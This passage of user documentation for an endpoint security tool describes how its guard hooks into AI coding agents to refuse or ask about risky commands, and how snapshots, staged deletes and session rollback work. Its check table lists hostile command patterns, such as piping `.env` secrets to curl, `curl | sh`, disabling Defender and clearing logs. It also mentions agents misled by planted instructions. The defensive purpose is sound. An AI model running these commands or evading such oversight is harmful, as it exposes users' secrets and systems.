PRH-WIN-010 once (the same break is not alerted again the next day). The check runs without
holding up events; if it finds a problem it runs again while nothing is written, so a record
being written at that moment is never taken for tampering. Cleared Windows logs are alerted
live by PRH-WIN-005 (Security event 1102 and System event 104).

`prohori service status` shows when the checkup last ran and how many checks need attention.
Over the pipe, `checkup` (any user) returns the last run in full, read as SYSTEM, and
`checkup_run` (any user) starts one, at most once every 30 seconds. After a fix or its undo it runs by itself. `prohori checkup` uses them:
when the service runs it shows the service's answer, read as SYSTEM, and reads from your prompt
only when the service is not running or cannot answer, or with `--local` (step 47d). The
service reads the per-user settings of the account that installed it, so another account on
the same PC sees that account's, not its own (`--local` reads its own).

## AI-agent guard

An AI coding agent runs commands and edits files as you. The guard reads what the agent wants
to do *before* it runs and answers **allow** (no objection), **ask** (you decide) or **deny**
(refused, with the reason given to the agent). It covers your own agent making a mistake as
much as an agent misled by something it read (S3.1, S3.3, S3.6, S3.7, S2.8). A delete it asks
about can be [taken back](#deletes-you-can-take-back), a runaway agent is
[paused](#the-velocity-breaker), and agents without hooks can run commands through
[`prohori guard exec`](#agents-without-hooks) (step 48, ADR-0076 and ADR-0077). Before a
change, what it is about to change is copied into a [snapshot](#snapshots-and-rollback) that
`prohori guard rollback` puts back, and the service's audit log records each change with its
hashes (S3.2, S3.4; step 49a, ADR-0078). Passwords and keys are kept from
[leaving in what the agent sends](#secrets) (S3.5; step 49b, ADR-0079), and the files the agent
trusts, its instructions, memory and the hook's settings, are
[checked against approved copies](#the-agents-own-files) (S3.8; step 49c, ADR-0080). The
[AI setup checkup](#ai-setup-checkup) shows which agents are on the PC and what in their setup
is risky (step 51a, ADR-0084). Cursor, Gemini CLI, Codex CLI and Cline get the same checks
through [their own hooks](#adding-it-to-other-agents) (step 52a, ADR-0087), and agents that let
you choose their shell through [`prohori-shell`](#agents-without-hooks) (step 52b, ADR-0088).

### Adding it to Claude Code

`prohori guard hook-config` prints the settings; it writes nothing:

```json
{
  "hooks": {
    "PreToolUse": [
      {
        "matcher": "Bash|PowerShell|Monitor|Write|Edit|MultiEdit|NotebookEdit|Read|Grep|Glob|WebFetch",
        "hooks": [
          {
            "type": "command",
            "command": "A:\\Prohori\\.venv\\Scripts\\python.exe",
            "args": [
              "-P",
              "-m",
              "prohori.endpoint.guard.hook"
            ],
            "timeout": 30,
            "onFailure": "block"
          }
        ]
      }
    ],
    "PostToolUse": [
      {
        "matcher": "WebFetch|WebSearch|Bash|PowerShell|Monitor|mcp__.*|Write|Edit|MultiEdit|NotebookEdit",
        "hooks": [
          {
            "type": "command",
            "command": "A:\\Prohori\\.venv\\Scripts\\python.exe",
            "args": [
              "-P",
              "-m",
              "prohori.endpoint.content.hook"
            ],
            "timeout": 30
          }
        ]
      }
    ],
    "PostToolUseFailure": [
      {
        "matcher": "Bash|PowerShell|Monitor|Write|Edit|MultiEdit|NotebookEdit",
        "hooks": [
          {
            "type": "command",
            "command": "A:\\Prohori\\.venv\\Scripts\\python.exe",
            "args": [
              "-P",
              "-m",
              "prohori.endpoint.content.hook"
            ],
            "timeout": 30
          }
        ]
      }
    ]
  }
}
```

Merge the `hooks` part into `%USERPROFILE%\.claude\settings.json` (every project) or a
project's `.claude\settings.json`. The command is the Python Prohori is installed in, so keep
Prohori installed there. With `args`, Claude Code starts it directly, without Git Bash or
PowerShell, so the same settings work with either shell and with paths that contain spaces.
`onFailure: block` stops the tool call if the hook cannot start, fails or times out, so a broken
guard does not let actions through. Claude Code then runs the guard before every shell command,
file change and file read. The guard never answers "allow": when it has no objection it says
nothing, so Claude Code's own permission rules and prompts still apply. It only adds questions
and refusals.

### Adding it to other agents

Cursor, Gemini CLI, Codex CLI and Cline each run a hook before a tool call, with the call in
their own JSON. `prohori guard hook-config --agent cursor` (or `gemini`, `codex`, `cline`)
prints the settings for that agent, and where they go on standard error; it writes nothing. The
hook is the same module started with `--agent NAME`: it translates the agent's call into the
shapes the guard checks, and the guard's answer back. The contracts were read from each agent's
documentation and source in December 2026 (Cursor 2026.11.22, Gemini CLI 0.66.0, Codex CLI
0.174.0, Cline 4.1.25).

| Agent | Where the settings go | What is checked | Can Prohori ask you? |
| ----- | --------------------- | --------------- | -------------------- |
| Cursor | `~/.cursor/hooks.json` | shell commands (`beforeShellExecution`); file writes, deletes, reads and searches (`preToolUse`) | For shell commands. Cursor's `preToolUse` ignores "ask", so a file call Prohori would ask about is refused. |
| Gemini CLI | `hooks` in `~/.gemini/settings.json` | `run_shell_command`, `write_file`, `replace`, `read_file`, `grep_search`, `glob` | Yes, even in YOLO mode. |
| Codex CLI | `~/.codex/hooks.json`, then trust it in `/hooks` | shell commands (`Bash`) and `apply_patch` (each file it adds, changes, moves or deletes) | No: Codex runs a call whose hook answers "ask", so the guard refuses instead. |
| Cline | `PreToolUse.ps1` (Windows) or `PreToolUse` in `~/Documents/Cline/Hooks` | `execute_command`, `write_to_file`, `replace_in_file`, `read_file`, `search_files`, `list_files` | No: a hook can only cancel, which stops the task until you resume it. |

Where an agent cannot put the question to you, what the guard would ask about is refused, with
the reason, "Prohori would ask you first, but this agent's hooks cannot ask, so it is refused",
as Claude Code's `bypassPermissions` mode already is. You can run the command yourself. Deletes
are not staged for these agents, because a staged delete needs your yes.

Three things are the same for every agent:

- **Never "allow".** With no objection, the hook gives the agent's neutral answer: nothing for
  Gemini CLI and Codex CLI, `{}` for Cursor, `cancel: false` for Cline. So the agent's own
  approval rules still apply.
- **Failing closed.** Input the hook cannot read, or a check that fails, refuses the call with
  a JSON answer and exit code 0. On Windows, Gemini CLI and Codex CLI run hooks through
  PowerShell, where an exit code 2 can arrive as 1, which they treat as a warning and let the
  call through. Cursor's settings set `failClosed`, so a hook that cannot start blocks the
  call. Cline goes on when a hook fails, so its script cancels the call itself when the guard
  gives no answer.
- **One command for PowerShell.** On Windows these agents run hook commands through
  PowerShell, so the command starts with the `&` call operator and a quoted path:
  `& 'C:\...\python.exe' -P -m prohori.endpoint.guard.hook --agent gemini`.

Calls are counted, snapshotted and recorded as for Claude Code. Their session names start with
the agent (`cursor:`, `gemini:`, `codex:`, `cline:`), so the velocity breaker keeps each agent's
sessions apart (`prohori guard resume cursor:ID`). Cursor also runs Claude Code's hooks from
`.claude/settings.json` with its own payloads; the Claude Code hook leaves those to the Cursor
adapter. The hook settings of these agents (`hooks.json` of Cursor and Codex, Codex's
`config.toml`, Gemini CLI's `settings.json`, Cline's hook script) are guard wiring: the agent is
asked before it changes them, an edit that removes the hook is refused, and the user-level files
are watched with [the agent's own files](#the-agents-own-files). The
[AI setup checkup](#ai-setup-checkup) reports each of these agents that has no guard hook.

Not covered yet: none of these hooks has run inside a real session of the agent (the contract
tests use payloads written from the documentation); Cline's command-line hooks (`tool_call`),
Cursor's MCP calls and Gemini CLI's `read_many_files` and `list_directory` are not checked; and
Cursor's command-line agent with `--force` runs a call its hook asks about. An agent with no
hook at all is covered only by the service, which follows the process tree of each agent it knows.

### What it checks

`prohori guard check` shows the same decision for any command line, in the shell the agent
would use (`--shell bash`, `powershell` or `cmd`; Claude Code's Bash tool on Windows is Git
Bash):

```bash
prohori guard check --shell bash --cwd 'C:\Users\User\proj' 'cd .. && rm -rf proj'
prohori guard check --shell powershell 'Set-MpPreference -DisableRealtimeMonitoring $true'
```

```text
ask: you would be asked first
  ask    delete-home       rm deletes c:\users\user\proj, a folder directly in your home folder, with everything in it
deny: refused
  deny   protection-off    Set-MpPreference turns part of Microsoft Defender off
```

| Check | Answer | When |
| --- | --- | --- |
| `delete-protected` | deny | A delete in Windows, Program Files, Prohori's data (also its folder in your home folder, `.prohori`, and any `.prohori-staging` folder), a key folder (`.ssh`, `.aws`, `.azure`, `.config\gcloud`, `.kube`, `.gnupg`, `.docker`, token files such as `.git-credentials`), any `.git` folder or a `protected_paths` folder; a whole drive; a folder that holds one of these; formatting or wiping a disk |
| `delete-home` | deny | Deleting the home folder, everything in it, or a personal folder in it (Documents, Desktop, Downloads, Pictures, Music, Videos, OneDrive and the like) |
| `delete-home` | ask | Deleting another folder directly in the home folder, such as an old project or `.cache` |
| `delete-wide` | ask | Data thrown away by a program of its own: `DROP` or `TRUNCATE` in a database's program, container volumes, `kubectl delete`, `terraform destroy`, a bucket at a cloud provider |
| `delete-wide` | ask | A recursive delete of the working folder itself or everything in it, or of anything outside it (the temporary folder excepted); `git clean -f`; `robocopy /MIR` |
| `delete-unknown` | ask | A recursive delete of something only known when it runs: `rm -rf "$DIR"`, `$(...)`, `xargs rm -r`, `Remove-Item $_`, `Get-ChildItem ... \| Remove-Item` |
| `bulk-delete` | ask | A recursive or wildcard delete of more files than `guard.bulk_delete_files` (default 100), counted on disk; folders tools rebuild (`node_modules`, `.venv`, `build`, `dist`, caches) are not counted |
| `write-protected` | deny | Writing in Windows, Program Files or Prohori's data (also `.prohori` in your home folder: the breaker's record and the staging folder) |
| `write-sensitive` | ask | Writing in a key folder, a `.git` folder (hooks, config) or a `protected_paths` folder |
| `read-keys` | ask | Reading or packing (`tar`, `zip`, `7z`, `Compress-Archive`) a key folder, token file or browser profile (Chrome, Edge, Brave, Firefox); inline code (`python -c`) that names one |
| `guard-wiring` | ask | Changing or deleting a Claude Code settings file, which holds this hook |
| `history-rewrite` | deny | `git push --force`, `-f`, `+branch`, `--mirror`; `git filter-repo`, `filter-branch` |
| `history-rewrite` | ask | `git push --force-with-lease` or deleting a remote branch, `reset --hard`, `branch -D`, `checkout -- .`, `restore`, `stash clear`, `reflog expire`, `gc --prune=now`, `update-ref -d` |
| `outbound` | ask | `git push`, `gh` commands that change something on GitHub, `curl`/`wget`/`Invoke-RestMethod` sending data, email, `scp`, `sftp`, `rsync` to another computer, `ssh`, publishing a package or image |
| `unsafe-shortcut` | ask | `--no-verify`, `--no-gpg-sign`, certificate checks off (`curl -k`, `--trusted-host`, `strict-ssl false`), `Set-ExecutionPolicy Bypass`, world-writable permissions, `git config core.hooksPath` |
| `protection-off` | deny | Turning off or excluding from Defender, turning the firewall off, stopping or disabling Prohori, Defender, the firewall, Sysmon or the event log service, protection registry keys, `bcdedit` changes, deleting restore points, `prohori service stop` or `uninstall` |
| `protection-off` | deny | On Linux: stopping, disabling, masking or removing a service that protects (ufw, firewalld, auditd, AppArmor, fail2ban, ClamAV, Falco, automatic updates and others), turning the firewall off or letting everything in (`ufw`, `iptables`, `nft`, `firewall-cmd`), `setenforce 0`, taking AppArmor's rules away, and kernel protections set to 0 (`sysctl`). On a Mac: `spctl`, `csrutil`, `fdesetup`, the application firewall and Time Machine |
| `protection-off` | ask | On Linux: other changes to the firewall's or SELinux' rules |
| `protection-off` | ask | Other Defender or firewall rule changes, `prohori respond release`, `prohori checkup fix --undo`, `prohori extensions block` or `unblock`, `prohori service sysmon`, `prohori policy reload` |
| `protection-off` | deny | `prohori respond approve`, `decline` and `reset-limit`: only you answer what Prohori asks |
| `protection-off` | deny | `prohori guard resume` and `prohori guard purge`: only you end a pause or delete staged files |
| `paused` | deny | Any change by a session the velocity breaker paused |
| `no-snapshot` | ask | A change Prohori cannot keep a copy of first: a file or folder over the [snapshot limits](#snapshots-and-rollback), one it cannot read, or a snapshot it cannot write |
| `history-rewrite` | ask | `prohori guard rollback` run by the agent |
| `history-rewrite` | deny | `prohori agents rollback` run by the agent (without `--dry-run`) |
| `agent-files` | deny | A file tool's edit that removes Prohori's hook from a Claude Code settings file |
| `agent-files` | ask | A file tool's write that adds signs of hidden instructions to an instruction or memory file, or leaves a settings file invalid; a shell command writing or deleting an instruction or memory file; a file changed outside the guard that now has such signs or lost the hook (raised once) |
| `protection-off` | deny | `prohori guard integrity --accept`: only you approve the agent's files |
| `secret` | deny | A command that sends data out and holds a password or key, or sends a file that is a secret file or holds one (also `curl -d "$(cat .env)"` and `cat .env \| curl -d @-`) |
| `secret` | ask | Reading a secret file (`.env`, `id_ed25519`, `.git-credentials`, ...) or a file holding a recognised key; writing a key into a file other than a secret file |
| `new-destination` | ask | In the `ask` network mode (the default): a command that connects to a host not on the agent's [network allow-list](#network-destinations), or to a host it cannot read (`curl https://$HOST/`) |
| `new-destination` | deny | The same in the `allowlist` mode, and a `WebFetch` of such a host |
| `new-destination` | ask | Writing a settings file that redirects later commands' traffic (`.curlrc`, `.npmrc`, `pip.ini`, `.gitconfig`, `~/.ssh/config`, ...) to a host off the list, or from a shell command |
| `outside-project` | ask | A write or delete outside the agent's [project folder](#the-project-folder), other than temporary folders, package caches and the agents' own folders (`deny` in the policy's `deny` mode) |
| `persistence` | ask | Making Windows start a program by itself: the registry's `Run` keys, `schtasks /create`, `Register-ScheduledTask`, `sc create`, `New-Service`; on Linux and a Mac `systemctl enable`, `crontab`, `at`, `systemd-run` with a time, `loginctl enable-linger`, `launchctl load` |
| `persistence` | ask | Writing or deleting a file that runs by itself at sign-in or when a terminal opens: `.bashrc`, `.profile`, `.zshrc`, PowerShell's profile, `.config/autostart`, `.config/systemd/user`, `LaunchAgents`, the Startup folder |
| `package-name` | ask | Installing or fetching a package (`pip`, `uv`, `pipx`, Poetry, PDM, `npm`, `pnpm`, Yarn, Bun, `npx`, `uvx`) whose name looks like a popular one ([below](#packages-an-agent-installs)) |
| `package-name` | deny | A package, or the exact version named, that is on the downloaded list of malicious packages |
| `imitated-site` | ask | Reaching a site, also with a web fetch, whose address imitates a known one or hides which site it is ([below](#sites-that-imitate-another)) |
| `elevation` | deny | `sudo`, `runas`, `gsudo`, `psexec`, `Start-Process -Verb RunAs` |
| `log-tampering` | deny | Clearing or turning off Windows event logs (`wevtutil cl`, `Clear-EventLog`), `auditpol /clear`, deleting the change journal; `auditctl` taking Linux' rules away (`journalctl --vacuum` is asked about) |
| `hidden-command` | ask | A program's name that is only made when the line runs (`$(...)`), a program written and run in the same line that deletes, writes or sends, and code run straight from a repository (`npx github:...`) |
| `hidden-command` | ask | What the guard cannot see into: anything piped into a shell or interpreter (`curl ... \| sh`, `base64 -d ... \| bash`, `iwr ... \| iex`), `eval` or `Invoke-Expression` of a variable, inline code (`python -c`, `node -e`) that deletes, writes, starts programs or sends data, an encoded command it cannot decode, a line it cannot read |

Writes and edits by the file tools (Write, Edit, NotebookEdit) and reads (Read, Grep, Glob) are
judged by the same path rules. Web fetches are checked against
the network mode and for imitated sites. MCP tools
get no objection here; the MCP proxy (step 50) checks them.

### How it reads a command

**Names are followed within a line** (step 90b, ADR-0178). A variable, an alias, a here-document or a script that the same line
sets up is put in its place before the line is judged, so `X=rm; $X -rf ...` is read as what it is. Loops, sums of texts
and files written by an earlier call are not followed. In particular, what a cmd `for` loop hands to the command after `do`
is not put into it (that command is checked with `%i` as written), and in bash's `$'...'` the letters written as numbers
(`\x72`) are not turned back.

**More ways that keys leave.** The guard asks before an agent prints all environment variables or a sign-in (`gh auth token`, cloud and
password programs), opens a key file with any program, copies files to a cloud or puts them on the internet, sets
a git setting that starts a program, or fetches a web address that carries a key or encoded text.

- **Three shells.** bash (Git Bash on Windows), PowerShell and cmd each have their own quoting,
  escapes, operators and redirections. Command substitutions (`$(...)`, backticks), PowerShell
  `(...)` and `{...}` blocks, and here-documents are handled: what runs inside is checked as a
  command of its own, a here-document's text is not.
- **Shells inside commands.** `bash -c`, `powershell -Command`, `-EncodedCommand` (decoded),
  `cmd /c`, `wsl`, `Start-Process`, `Invoke-Expression` of fixed text, and wrappers (`sudo`,
  `env`, `nohup`, `timeout`, `xargs`, `uv run`, `python -m prohori`) are looked through, up to
  four levels deep. Each is handed its command as that shell reads it, also in Git Bash's
  `cmd //c` spelling.
- **One line has one budget.** More than 2,000 commands or listed paths, or braces that make more
  words than are read, are asked about.
- **Paths as the shell sees them.** `~`, `$HOME`, `$env:USERPROFILE` and `%USERPROFILE%` are
  the home folder; Git Bash's `/c/...` and WSL's `/mnt/c/...` are `C:\...`; `\\?\` prefixes,
  `..` and letter case are normalised; relative paths are joined to the agent's working folder,
  and `cd`, `pushd` and `popd` are followed through the line (`cd .. && rm -rf proj`), into
  shells inside it, and end with a bash subshell or an inner shell.
- **Quoted names stay names.** A quoted `"app/[id]"` in bash, or PowerShell's `-LiteralPath`, is
  that one folder, and a quoted comma is part of a name.
- **PowerShell's names.** Aliases count (`rm`, `del`, `ri` are `Remove-Item`; `sc` is
  `Set-Content` while `sc.exe` is the service tool), parameters may be shortened (`-r`, `-fo`),
  and `-WhatIf` alone or `-WhatIf:$true` changes nothing.

### Deletes you can take back

When the guard *asks* about a delete (a wide, home-folder or bulk delete) and the command is a
single plain delete (`rm`, `Remove-Item`, `rd`, `del`, with nothing piped, redirected or
chained), the hook rewrites it to `prohori guard rm` and still asks. Claude Code shows you the
rewritten command; if you allow it, the files go to the staging folder instead of being deleted.
A refusal stays a refusal, and a small delete inside the project is not touched.

```json
{
    "hookSpecificOutput": {
        "hookEventName": "PreToolUse",
        "permissionDecision": "ask",
        "permissionDecisionReason": "Prohori guard: rm deletes more than 100 files (c:\\users\\user\\appdata\\local\\temp\\prohori-demo\\proj\\old-results) [bulk-delete]. If you allow it, Prohori moves the 1 item(s) to its staging folder instead of deleting them; `prohori guard restore` brings them back",
        "updatedInput": {
            "command": "'A:/Prohori/.venv/Scripts/python.exe' '-m' 'prohori' 'guard' 'rm' '-f' '-r' '--session' '9b1f' 'C:/Users/User/AppData/Local/Temp/prohori-demo/proj/old-results'"
        }
    }
}
```

```text
$ prohori guard rm -f -r old-results
staged  C:\Users\User\AppData\Local\Temp\prohori-demo\proj\old-results
staging 20261211T202331Z-de96b7: 240 file(s), 1.8 KiB; restore with: prohori guard restore 20261211T202331Z-de96b7
$ prohori guard staged
20261211T202331Z-de96b7  staged             240 file(s)    1.8 KiB  C:\Users\User\AppData\Local\Temp\prohori-demo\proj\old-results
staged in total: 1.8 KiB
$ prohori guard status
limit: 40 changing calls in 60 s; bulk deletes over 100 files are asked about
state: C:\Users\User\AppData\Local\Temp\prohori-demo\home\.prohori\guard
  9b1f  1 recent
staged: 1 staging(s), 1.8 KiB
```

- **Only a rename.** Staging moves each item with a rename on the same drive: nothing is copied,
  so it is instant, uses no extra space, never follows a link or junction into what it points
  to, and `prohori guard restore ID` brings back the same bytes, empty folders included. What
  cannot be renamed (a file in use, a drive without a staging folder) is left in place and the
  command says so; it is never deleted instead.
- **Where.** `%USERPROFILE%\.prohori\guard\staging` (`~/.prohori/guard/staging`), one folder
  per staging with a `manifest.json`. Not under `AppData`: Python from the Microsoft Store
  writes there into its own package folder, where your shells, and the guard's protected
  areas, would not find it. `prohori guard status` shows the folder in use. A path on another drive goes to `.prohori-staging` at the top of that drive,
  so a large folder never lands on the system drive. The manifest is written before the first
  move and after each one, so a staging cut short can still be restored.
- **Restoring** never overwrites: if something is at the original path again, the item stays in
  staging and the command says so. It also stays there if a folder on the way has become a link
  or junction since.
- **Space.** Staged files stay until you purge them. `prohori guard staged` and
  `prohori guard status` show how much is held; `prohori guard purge ID` or
  `--older-than DAYS` deletes them for good, after asking you at the terminal.
- Wildcards are expanded the way the shell would (bash leaves out names starting with a dot,
  PowerShell does not), up to 500 paths; a longer list, a delete that takes only part of what
  it names (`-Include`, `-Exclude`, `-Filter`, `-Stream`, `del /a`, `del /s`) or anything else
  is asked about without a rewrite.

### Limits for a session

```yaml
guard:
  budget:
    changes: 500        # changing calls one session may make
    tokens: 2000000     # tokens one session may use
```

Both are off until you set them. A session over its limit is paused, as by the [velocity breaker](#the-velocity-breaker): over `changes` its changing calls are
refused, over `tokens` every call, since only that ends the spending. `prohori guard resume SESSION` at your own terminal gives it as much again.

- **Tokens are read from the record Claude Code keeps** of the session: input, output and what is written to the cache. What is read from the cache costs a small
  part of that and is not counted. Prohori takes only the numbers out of the record, on your PC.
- **It is no bill.** Prices change and differ by model, so there is no limit in money; set one with your provider as well.
- **Subagents** keep records of their own, which are not counted. Other agents than Claude Code name no record; for them only `changes` counts.

### The velocity breaker

Each Claude Code session's changing calls (file writes and edits, and shell commands that
write, delete or have a finding) are counted. More than `guard.velocity` (default 40 in a
minute) pauses the session: from then on its changes are refused, with the reason and the
command to end the pause, until you run `prohori guard resume SESSION` at your own terminal.
Reads and commands that change nothing still pass, so the agent can explain itself. Measured
on real coding-agent sessions (8,345 changing calls over eight sessions), the busiest minute
had 16, so the default leaves 2.5 times that.

`prohori guard status` lists counted and paused sessions and what is staged. The record is a
SQLite file in `.prohori` in your home folder; hooks of parallel tool calls count inside one
transaction, so a burst cannot slip past the limit. A record that cannot be read is set aside
and started again (that call is asked about); `prohori guard resume --reset` does the same by
hand.

### Snapshots and rollback

Before a changing call the guard allows or asks about, the hook copies what the call is about to
change into a snapshot in `.prohori\guard\snapshots` in your home folder:

| What | Kept | Put back by `rollback` |
| ---- | ---- | ---------------------- |
| A file a tool writes or edits, or a command writes to (`>`, `cp`, `Set-Content`, ...) | Its content, or that it did not exist | The content; a file that did not exist is removed |
| A folder a command deletes | Every file in it (up to 200 files) and its empty folders | Missing or changed files; files added since stay |
| A registry key (`reg add`, `Set-ItemProperty HKCU:\...`, `Remove-Item HKCU:\...`) | The key, its values with their types and its subkeys | Values and subkeys as they were; a key the agent created is removed |
| An environment variable (`setx`, `[Environment]::SetEnvironmentVariable(..., 'User' or 'Machine')`) | Its value and type, or that it was not set | The value (programs started afterwards see it); a new one is removed |
| A git repository (`git commit`, `reset`, `checkout`, `rebase`, `stash`, `branch`, `add`, ...) | `HEAD`, every branch and tag, and the index (staged changes) | Refs and `HEAD` with `git update-ref`, and the index; refs made since are removed |

```bash
prohori guard snapshots                 # what was kept, oldest first
prohori guard show ID                   # compared with now, with the diff
prohori guard rollback ID [--force]     # put it back
```

`prohori guard show` after an agent's `Edit` (real output, from a temporary folder):

```text
snapshot 20261211T214632Z-b64a0f (agent, 2026-12-11T21:46:32.815795+00:00)
  Edit: Edit C:\Users\User\AppData\Local\Temp\prohori-demo\shop\config.py
  session: demo
as recorded  file        C:\Users\User\AppData\Local\Temp\prohori-demo\shop\config.py
    --- a/config.py
    +++ b/config.py
    @@ -1,2 +1,2 @@
     PRICE = 10
    -TAX = 0.15
    +TAX = 0
recorded diff diff-1.patch: matches its recorded hash
```

and `prohori guard rollback` of it:

```text
restored   file        C:\Users\User\AppData\Local\Temp\prohori-demo\shop\config.py
what was there is kept in snapshot 20261211T214637Z-7e8b78 (roll that back to undo)
```

- **Nothing is put back through a new link.** If a folder on the way to a file has become a
  link or junction since the copy was taken, the file is left as it is and the rollback says so,
  also with `--force`. On Linux and macOS a file keeps its permissions.
- **A rollback can be rolled back.** It first snapshots everything it is about to overwrite; an
  item it cannot keep that way (too many files now) is skipped unless you add `--force`.
- **Your later edits are not overwritten.** For `Write`, `Edit` and `MultiEdit` the guard knows
  exactly what the file will hold (from the tool's input, matching Windows line endings and
  keeping a byte-order mark as the file tools do), so it records the hash before and after, and
  the diff. A file that now matches neither was changed by someone else afterwards:
  `rollback` leaves it and says so, unless you add `--force` (and then the current file is in
  the rollback's own snapshot). For shell commands, registry
  keys and git state the same check needs the hook that runs after the call (Claude Code), which
  records what the command left; without it only the state before is known. Their diff is made
  by `show` against the file as it is now.
- **What cannot be kept is asked about first** (`no-snapshot`): a file over `max_file_mb`, a
  change whose copies would take more than `max_action_mb`, a folder of more than 200 files, a
  file it cannot read. Links are left as they are, and folders tools rebuild (`node_modules`,
  `.venv`, caches) are not copied. A delete that is [staged](#deletes-you-can-take-back) is not
  copied as well.
- **Targets only known when a command runs** (`> "$OUT"`, `rm $(cat list)`) cannot be copied;
  the snapshot lists them. Scripts the agent runs are not looked into.
- **Space.** Snapshots are kept for `keep_days` (default 14) and the store is held under
  `max_total_mb` (default 1 GB), the oldest going first; the hook checks at most once an hour.
- **Commits are not copied.** A ref is set back to a commit still in the repository (git keeps
  unreferenced commits for two weeks by default; `git gc --prune=now` is asked about), and a
  rollback checks first. Repositories using the newer `reftable` format, or with more than 5,000
  loose refs, are not snapshotted (and not asked about).
- **The registry** is read and written through `winreg` (64-bit view). Machine-wide values
  (`HKLM`, `setx /M`) can only be put back from an administrator prompt.

**Records in the audit log.** When the Prohori service runs, the hook sends each call that
changes something or is refused or asked about to the service, which appends it as an `agent`
record to the [audit log](#the-audit-log), signed and chained, where the agent cannot change it.
A record carries the session, tool, verdict and checks, the programs a command ran, the SHA-256
of the command line, and for each item its SHA-256 before and after and the SHA-256 and line
counts of the diff; it carries no file content or command text, which could hold secrets.
`prohori guard show` checks each diff in the snapshot against the hash in its manifest, and the
same hashes in the audit log show whether the snapshot was changed since. The service accepts
any user's records (the transport, not the record, names the user) and writes at most 120 a
minute and 2,000 an hour, since the audit log keeps every file. The hook waits at most half a
second for the service, then goes on; without a service nothing is sent. The snapshot is kept
either way.

### Session timeline

`prohori agents sessions` lists the agent sessions the guard's hook saw, one sentence each, the
latest first; `prohori agents session ID` tells one session's story (step 54a, ADR-0095). The
start of an id is enough. The example is the synthetic session the tests use:

```text
Claude Code, 2026-12-24 10:02-10:30, project shop: changed 4 files, ran 7 commands, 1 refused, 1 asked about (answer not recorded), 1 delete staged, 1 rollback
Session 8c1f6a52-2f0e-4c5e-9a4b-0000000054a1
Project folder: C:\Users\me\shop

Files changed
  build-old: deleted (staged)
  notes.txt: deleted
  src\cart.py: changed, +7 -3 lines
  tests\test_cart.py: created, +18 -0 lines

Network: hosts its commands named
  pay.example.com: 1 call

What happened
  2026-12-24
  10:02:00  ran           git status
  10:02:20  ran           Edit src\cart.py
                          put it back: prohori guard rollback 20261224T080201Z-000001
                          audit record 41
  10:02:45  ran           Write tests\test_cart.py
                          put it back: prohori guard rollback 20261224T080202Z-000002
                          audit record 42
  10:03:10  ran           Edit src\cart.py
                          the copy from before is not kept here
  10:03:30  failed        uv run pytest -q
  10:04:00  ran           rm notes.txt
                          put it back: prohori guard rollback 20261224T080204Z-000004
  ...
```

```bash
prohori agents sessions [-n 20]            # one sentence per session
prohori agents session ID [--page 2]       # the timeline, 50 steps a page
prohori agents session ID --files          # every changed file, not summed up per folder
prohori agents session ID --dir C:\ProgramData\Prohori\audit   # linked to the signed records
```

- **Where it comes from.** The hook adds every command, and every change, refusal and question,
  to a session log, `sessions.db` in `.prohori\guard` in your home folder. No service is needed.
  Secrets in commands are replaced as in the audit records, and commands are cut to 500
  characters. Rows are kept as long as snapshots (`keep_days`, 14 by default), at most 50,000.
  Plain file reads and searches are not logged.
- **What counts as done.** Claude Code runs a second hook after a call, which notes that it ran
  or failed and what it left in the files, registry keys and git state the snapshot covers. So a
  command you declined, or that changed nothing, is not counted as a change. A call that does
  not report back is `not finished`: you declined it at Claude Code's own prompt, or it was
  cancelled while it ran, and then it may have changed things. This hook needs the
  settings `prohori guard hook-config` prints from this version on: print them again and replace
  the earlier ones.
- **Other agents** (Cursor, Gemini CLI, Codex CLI, Cline) have only the hook before a call here:
  their calls are shown as `allowed` (not confirmed), or as `asked` with the answer not
  recorded, and the files they name as `may have changed`.
- **`--dir`** also reads the service's [audit log](#the-audit-log) and shows the number of each
  step's signed record. The session log itself is not signed: a program running as you could
  change it, so where the two differ, trust the audit log (after `prohori audit verify`).
- **Files changed** lists what the guard could name before the call. Files git rewrites
  (`checkout`, `reset --hard`, `stash`, `pull`) are not in it, only the command is; a call that
  changes more than 50 things is listed with the first 50.
- **Copies run out before the story does** when the snapshot store reaches its size limit: the
  step then says that its copy is not kept any more.
- **Not in the story:** what a script does on its own (only the command that started it), agents
  without hooks (the service [follows their processes](#agents-without-hooks) instead), what a
  background command changes after it started, and calls while the log was locked for more than
  a second. Tools of MCP servers are not logged either.

### Exporting a session

`-f html` and `-f pdf` write a whole session, every step and every file, to one file to keep or
to show to someone (step 54c, ADR-0097):

```bash
prohori agents session ID -f html -o session.html
prohori agents session ID -f pdf -o session.pdf      # needs the pdf extra
prohori agents session ID --summary                  # adds a paragraph from a model on this PC
```

- **Read it before you share it.** Passwords and keys Prohori recognised are replaced, as in the
  session log. File and folder names (often with your account name), commands and host names are
  not.
- The page loads nothing and runs nothing: no scripts, no links, no outside content. A PDF lists
  the first 1,000 files, hosts and steps and says how many more there are.
- An existing file is never overwritten. When an agent runs the export, the guard treats the file
  as one the agent writes.
- The commands that put things back work only on the PC the session ran on, while the copies last.

`--summary` works with every format. It asks a language model **on this PC** for one paragraph,
and nothing else: set `PROHORI_LLM_PROVIDER=ollama` and `PROHORI_LLM_MODEL`
([how to run one](LLM_ANALYST.md#running-a-local-model)). A session shows your own work, so it
is never sent away: with Gemini, a server on another machine or an Ollama cloud model, there is no
summary, only a message saying why. What the model gets has secrets, account names and email
addresses replaced ([details](LLM_ANALYST.md#session-summaries)). Its paragraph is
marked as written by a model and stands beside Prohori's own sentence, never in place of it: a model
can be wrong, and a command can hold text written to mislead it.

### Rolling a session back

`prohori agents rollback ID` undoes one session: the files, registry keys, environment variables
and git state it changed, and the deletes it staged (step 54b, ADR-0096). It shows everything
first and asks at your terminal; `--dry-run` only shows. The example is real output, with
the folder's path shortened; `app.py` was edited by hand after the session:

```text
Claude Code, 2026-12-22 22:08-22:08, project shop: changed 3 files, ran 2 commands

Prohori would put these back
  C:\Users\me\shop\notes.txt: put back
  C:\Users\me\shop\config.py: put back

Left as they are
  C:\Users\me\shop\app.py: changed by something other than the session's recorded actions
  To put one of these back anyway, see its steps in the session and use `prohori guard rollback SNAPSHOT --force`.

This session was active a moment ago: stop the agent first.

Put back 2 item(s)? [y/N]: y
restored   file        C:\Users\me\shop\notes.txt
restored   file        C:\Users\me\shop\config.py
To undo this rollback: prohori guard rollback 20261222T160829Z-70e305
```

- **It never overwrites what the session cannot account for.** For each file it follows the
  history: what was there before each action must be what the action before it left, and what is
  there now must be what the last one left. If you, your editor, a formatter or another program
  changed the file in between or afterwards, it stays as it is and is listed. There is no switch
  to force a whole session; `prohori guard rollback SNAPSHOT --force` does it for one snapshot.
